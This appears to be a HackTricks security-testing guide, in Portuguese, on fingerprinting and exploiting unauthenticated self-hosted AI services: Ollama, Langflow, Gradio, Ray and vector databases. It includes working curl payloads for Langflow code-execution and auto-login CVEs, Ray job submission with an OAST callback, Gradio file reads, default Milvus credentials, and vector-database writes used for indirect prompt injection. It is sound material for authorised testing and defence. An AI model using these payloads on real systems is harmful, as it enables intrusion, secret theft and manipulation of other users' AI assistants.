# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Serviços de IA auto-hospedados expostos

{{#include ../banners/hacktricks-training.md}}

As equipes que desenvolvem funcionalidades de IA costumam executar seus próprios executores de modelos, construtores de agentes, interfaces de demonstração, clusters de computação e bancos de dados vetoriais. Muitas dessas ferramentas foram projetadas para um laptop ou uma rede de laboratório fechada, por isso **não têm autenticação por padrão** ou são distribuídas com um atalho de autenticação ativado. Quando esse serviço fica acessível ao invasor, o impacto geralmente se enquadra em um destes grupos:

- Uso gratuito de GPUs e modelos, além do roubo de modelos privados.
- Exposição de prompts, documentos e embeddings.
- Exposição de segredos do ambiente do processo (chaves de provedores de LLM, credenciais de nuvem).
- Execução de código, porque algumas dessas APIs executam código **como funcionalidade**.

Esta página descreve como encontrar esses serviços e o que testar em cada tipo de API. Para proteger um servidor de inferência auto-hospedado e evitar o vazamento de `/slots` do llama.cpp, consulte [proteção da inferência de LLM auto-hospedada](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Para arquivos de modelo maliciosos, consulte [RCE em modelos de IA](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Identificação por fingerprint

Envie estas solicitações sem credenciais. Uma resposta JSON com os campos esperados identifica o produto e, muitas vezes, a versão, indicando quais das verificações abaixo se aplicam. As portas são os padrões documentados ou as portas usadas nos exemplos oficiais de execução de execução.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Produto | Porta comum | Solicitação sem autenticação | O que o identifica |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON da versão, lista de modelos locais |
| Langflow | 7860 | `GET /api/v1/version` | JSON da versão do Langflow |
| Gradio | 7860 | `GET /config` | Configuração do app com a versão do Gradio e os IDs dos componentes |
| Painel do Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, lista de tarefas enviadas |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Valor de heartbeat, versão do Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Versão do Qdrant, lista de coleções |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Versão do Weaviate, classes |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Lista de coleções ou erro de autenticação |

Esses serviços também costumam ser publicados atrás de um proxy reverso com um prefixo de caminho (por exemplo, `/ollama/` ou `/ray/`); portanto, repita as solicitações com qualquer prefixo encontrado em pacotes JavaScript ou na documentação da API.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>APIs de inferência e gerenciamento de modelos sem autenticação

Em geral, os executores de modelos expõem uma única API REST que combina rotas de inferência com rotas administrativas. O Ollama é um bom exemplo. Ele não tem autenticação integrada e, por padrão, se vincula a `127.0.0.1:11434`, enquanto `OLLAMA_HOST` altera o endereço de vinculação.<sup>[[1]](#references)[[15]](#references)</sup> A imagem oficial do Docker define `OLLAMA_HOST=0.0.0.0:11434` dentro do contêiner, declara `EXPOSE 11434` e não tem uma instrução `USER`, então o servidor é executado como root no contêiner.<sup>[[16]](#references)</sup> `EXPOSE` não publica a porta no host, portanto, a acessibilidade pelo host depende da implantação. Os comandos `docker run` documentados usam `-p 11434:11434`, e o Docker publica esse tipo de mapeamento em todas as interfaces do host, a menos que seja informado um IP de host.<sup>[[17]](#references)[[18]](#references)</sup>

O que cada grupo de rotas oferece a um invasor:<sup>[[2]](#references)</sup>

| Rotas | Impacto quando não há autenticação |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Lista de modelos locais e carregados, incluindo modelos personalizados privados |
| `POST /api/show` | Detalhes do modelo, incluindo o Modelfile, o template e o **prompt do sistema** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Inferência gratuita no hardware da vítima |
| `POST /api/pull`, `/api/push` | Fazer o servidor baixar de um registro escolhido pelo invasor ou enviar um modelo para ele |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Criar, substituir ou excluir modelos |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Uma lista de modelos retornada sem credenciais já comprova a exposição. Os modelos personalizados geralmente incluem um prompt de sistema interno em `/api/show`. Uma solicitação de pull ao seu host comprova que o servidor busca manifestos em registros escolhidos pelo invasor. Um `/api/push` para o seu registro transforma a exposição em roubo de modelos. Não chame rotas de criação ou exclusão em alvos reais.

As solicitações de pull de registros também representam uma superfície de ataque ao analisador, pois o servidor armazena blobs usando valores do manifesto remoto. No Probllama (CVE-2024-37032, corrigido no Ollama 0.1.34), o `digest` do manifesto era usado como nome de arquivo sem validação. Assim, um registro malicioso poderia gravar arquivos fora do diretório de blobs usando sequências `../`. Enviar um manifesto preparado cujo digest apontava para um arquivo local vazava esse arquivo para o registro do invasor. A Wiz obteve execução remota de código (RCE) no Docker, onde o servidor é executado como root, gravando uma biblioteca compartilhada e adicionando-a a `/etc/ld.so.preload`, depois chamando `/api/chat` para que um novo processo a carregasse.<sup>[[15]](#references)</sup> Quando um executor pode fazer pull de registros arbitrários, verifique como ele converte os campos do manifesto em caminhos.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>APIs projetadas para executar código

Relacionado: [substituições de código de fluxo de trabalho por solicitação no Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>APIs de envio de tarefas

As estruturas de computação distribuída têm a execução de código como principal funcionalidade. A API Ray Jobs na porta do painel (8265) aceita um comando de shell `entrypoint` e o executa no cluster.<sup>[[19]](#references)</sup> A pesquisa Oligo ShadowRay relata que a API Jobs não tem autorização e que o painel está vinculado a `0.0.0.0`. A CVE-2023-48022 correspondente é contestada porque o Ray se destina a ser executado apenas dentro de uma rede controlada.<sup>[[20]](#references)</sup> O Ray adicionou autenticação opcional por token (`RAY_AUTH_MODE=token`) na versão 2.52.0. O Ray 2.59 a habilita por padrão em clusters locais iniciados com `ray.init()`; `ray start --head` ainda pode ser iniciado sem autenticação se não houver um token disponível. O Ray documenta uma adoção mais ampla da autenticação padrão na versão 2.61; portanto, verifique a versão implantada e o modo de inicialização em vez de presumir que o painel está aberto.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

Painéis desse tipo também têm rotas auxiliares que vale a pena sondar em versões antigas. Antes do Ray 2.8.1, `/log_proxy?url=` buscava qualquer URL HTTP(S) (SSRF para metadados da nuvem) e `/api/v0/logs/file` aceitava um caminho `filename` arbitrário, ambos sem autenticação.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Endpoints de “validação” de código que executam definições de funções

Ferramentas de criação de agentes que aceitam componentes Python personalizados às vezes “validam” o código analisando-o com `ast` e executando apenas as definições de função com `exec()`. Isso não é seguro. O Python avalia **decoradores e valores padrão dos argumentos ao definir a função**; portanto, o código colocado ali é executado mesmo que o corpo da função nunca seja executado. O `POST /api/v1/validate/code` do Langflow funcionava dessa maneira e não exigia autenticação antes da versão 1.3.0 (CVE-2025-3248). Lançar uma exceção que contenha a saída do comando faz com que o endpoint retorne essa saída na resposta:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Teste qualquer endpoint que compile, analise ou “verifique” código fornecido pelo usuário para detectar esse padrão e prefira um callback DNS como prova.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Recuperar variáveis criptografadas do Langflow

Depois de obter execução de código no processo do Langflow, procure o banco de dados e o segredo da instância em `LANGFLOW_SECRET_KEY` ou no arquivo gerado `secret_key`.<sup>[[34]](#references)[[37]](#references)</sup> O arquivo foi encontrado em `/app/data/.cache/langflow/secret_key` em um contêiner relatado, mas ambos os caminhos dependem da implantação.<sup>[[34]](#references)</sup> O Langflow criptografa linhas do tipo `Credential` na tabela `variable` com Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Consulte essas linhas e use `user_id` para identificar o proprietário de cada segredo armazenado.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Use o auxiliar de descriptografia da versão instalada do Langflow em vez de passar o segredo da instância diretamente para o Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Até a versão 1.10.0, segredos curtos (com menos de 32 caracteres) geravam uma chave Fernet por meio de `random` do Python com semente fixa. A partir da versão 1.10.1, a nova criptografia deriva a chave com SHA-256, enquanto `get_fernet_for_decryption()` ainda pode ler textos cifrados mais antigos usando uma alternativa com chave legada.<sup>[[34]](#references)[[35]](#references)</sup> Segredos mais longos seguem uma ramificação separada de preenchimento base64, portanto, a derivação correta depende tanto do comprimento da chave quanto da versão.<sup>[[34]](#references)[[35]](#references)</sup> Para obter acesso subsequente a partir do mesmo contêiner, consulte [exposição do soquete de execução](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) e [metadados da instância na nuvem](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Rotas de login automático e de token de superusuário padrão

Ferramentas para usuário único geralmente vêm com um atalho que faz login de todos os visitantes como administrador. No Langflow, quando `AUTO_LOGIN` está habilitado, `GET /api/v1/auto_login` retorna tokens do superusuário padrão para qualquer solicitante. Quando está desabilitado, a rota responde `Auto login is disabled.`.<sup>[[23]](#references)</sup> O Langflow OSS das versões 1.0.0 a 1.10.0 o habilitava por padrão (CVE-2026-9103). Combiná-la com a rota autenticada de validação de código acima restaura a RCE não autenticada (CVE-2026-9198, reportada por Harish Kolla).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Os pacotes oficiais das versões atuais e as imagens Docker desabilitam o login automático e exigem uma senha de superusuário, mas as ramificações de desenvolvimento o mantêm habilitado.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Mesmo sem execução de código, um token de superusuário dá acesso a todos os fluxos e às credenciais de provedores armazenadas. Para uma verificação relacionada de pré-requisito em testes automatizados, consulte [Bots de pentest de IA em caixa-preta para a Web](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Rotas de disponibilização de arquivos e RPC em interfaces de demonstração de ML

Frameworks de demonstração de ML disponibilizam arquivos enviados e gerados por meio de uma rota genérica e permitem que o frontend chame auxiliares de componentes no servidor. O Gradio expõe `/config`, `/upload` e `/file=<path>` para isso.<sup>[[5]](#references)</sup> Vale a pena testar dois padrões em qualquer framework semelhante:

- **Travessia de diretórios a partir de um subdiretório de upload:** se a rota de arquivos apenas verificar se o caminho começa dentro da pasta temporária, envie um arquivo para criar um subdiretório e, em seguida, saia dele usando `../` ou `%2e%2e%2f`. O Gradio das versões 4.0 a 4.10 era vulnerável dessa forma (CVE-2023-51449).<sup>[[26]](#references)[[27]](#references)</sup> Envie a solicitação com `curl --path-as-is` para que o cliente não normalize o caminho.
- **Despacho de métodos arbitrários:** um endpoint que chama `getattr(component, fn_name)` usando uma entrada fornecida pelo usuário permite que o invasor chame auxiliares internos. Antes da versão 4.13.0, o `/component_server` do Gradio fazia isso. Nas versões 4.3 a 4.12, `move_resource_to_block_cache` copiava qualquer arquivo local para o cache, de onde podia ser baixado por `/file=`. Nas versões 3.47 a 3.50.2, outros auxiliares permitiam leitura de arquivos e SSRF com leitura completa.<sup>[[26]](#references)[[28]](#references)</sup> Um servidor corrigido responde `Function not found.` para auxiliares que não estejam marcados como funções do servidor.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

No Hugging Face Spaces, os segredos do Space são variáveis de ambiente, portanto `/proc/self/environ` é o arquivo mais valioso. A Horizon3 o leu usando um cabeçalho HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Bancos de dados vetoriais usados por RAG

O RAG armazena trechos dos documentos originais, seus embeddings e metadados em um banco de dados vetorial, e o assistente insere os principais resultados no prompt. Portanto, o acesso de leitura expõe o **texto simples de documentos privados**. O acesso de gravação permite que um invasor insira trechos que são posteriormente recuperados nos prompts de outros usuários, o que constitui uma injeção indireta de prompt persistente (consulte [Prompts de IA](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

Para bancos de dados vetoriais auto-hospedados, verifique se a autenticação está configurada ou se o acesso anônimo está habilitado:

- **Qdrant**: instâncias implantadas por conta própria escutam em todas as interfaces sem autenticação. Quando configurada, a chave é enviada no cabeçalho `api-key` ou como `Authorization: Bearer`. Podem existir chaves somente de leitura e específicas de cada coleção.<sup>[[11]](#references)</sup>
- **Chroma**: a autenticação está desabilitada por padrão. A autenticação por token usa `Authorization` ou `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: quando o acesso anônimo está habilitado, as solicitações sem credenciais são autenticadas como `user: anonymous` e recebem as permissões atribuídas a esse usuário.<sup>[[30]](#references)</sup>
- **Milvus**: a autenticação fica desativada, a menos que `common.security.authorizationEnabled` seja `true`. Quando ativada, o usuário padrão `root` tem a senha `Milvus`, e o formato do token é `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Uma resposta contendo dados privados sem credenciais indica exposição. Quando a autenticação está habilitada, avalie separadamente qualquer conta padrão que não tenha sido alterada:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Verifique se os payloads contêm texto de documentos, identificadores de usuários ou nomes de locatários. Para demonstrar acesso de gravação sem corromper dados de produção, crie e exclua imediatamente uma coleção vazia com um nome claro, e somente quando o escopo permitir.

A autenticação nesses servidores também pode ocorrer tarde demais. No servidor Python FastAPI do Chroma (da versão 1.0.0 até pelo menos a 1.5.8, CVE-2026-45829), a rota de criação de coleções construía a função de incorporação fornecida pelo cliente antes da verificação de autenticação. Uma configuração que fazia referência a um modelo do Hugging Face controlado por um invasor com `trust_remote_code: true` executava o código do invasor mesmo quando a solicitação era rejeitada. O frontend Rust não foi afetado.<sup>[[32]](#references)</sup> Quando uma solicitação inclui configuração de modelo ou plugin, teste-a sem credenciais e monitore se há uma busca de saída para o repositório do seu modelo.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Perguntas frequentes sobre o Ollama](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Documentação da API do Ollama](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [README do Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Código-fonte do Langflow - endpoints da API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Código-fonte do Gradio - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Código-fonte do Gradio - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Código-fonte do Ray - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, versões 2.6.3 e 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Código-fonte do Chroma - padrões do cliente Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Código-fonte do Chroma - rotas do servidor FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - Segurança](https://qdrant.tech/documentation/security/)
- [12] [Especificação OpenAPI do Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Especificação OpenAPI do Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Conectar-se ao servidor Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: vulnerabilidade de execução remota de código no Ollama (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Dockerfile do Ollama](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Documentação do Docker do Ollama](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [API REST de jobs do Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: primeira campanha de ataque conhecida direcionada a cargas de trabalho de IA, explorada em ambiente real](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Autenticação por token Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - Inseguro em qualquer velocidade: explorando o Python Exec para obter RCE não autenticada no Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Código-fonte do Langflow - roteador de login](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Explorando vulnerabilidades de leitura de arquivos no Gradio para roubar segredos do Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Comunicado do Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit de correção do Gradio para `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Autenticação nativa do Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - Autenticação](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - Autenticar acesso de usuários](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast disponibilizado antes da autenticação](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Boletim de segurança da IBM - Execução remota de código sem autenticação por meio de desvio do login automático e validação de código (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Aviso do Langflow — derivação fraca de chave Fernet e recuperação de credenciais](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Origem da derivação da chave de autenticação e da descriptografia do Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Fonte de armazenamento de variáveis do Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — Mesmo invasor, outra porta](https://www.vulncheck.com/blog/microsoft-secret-hunter)
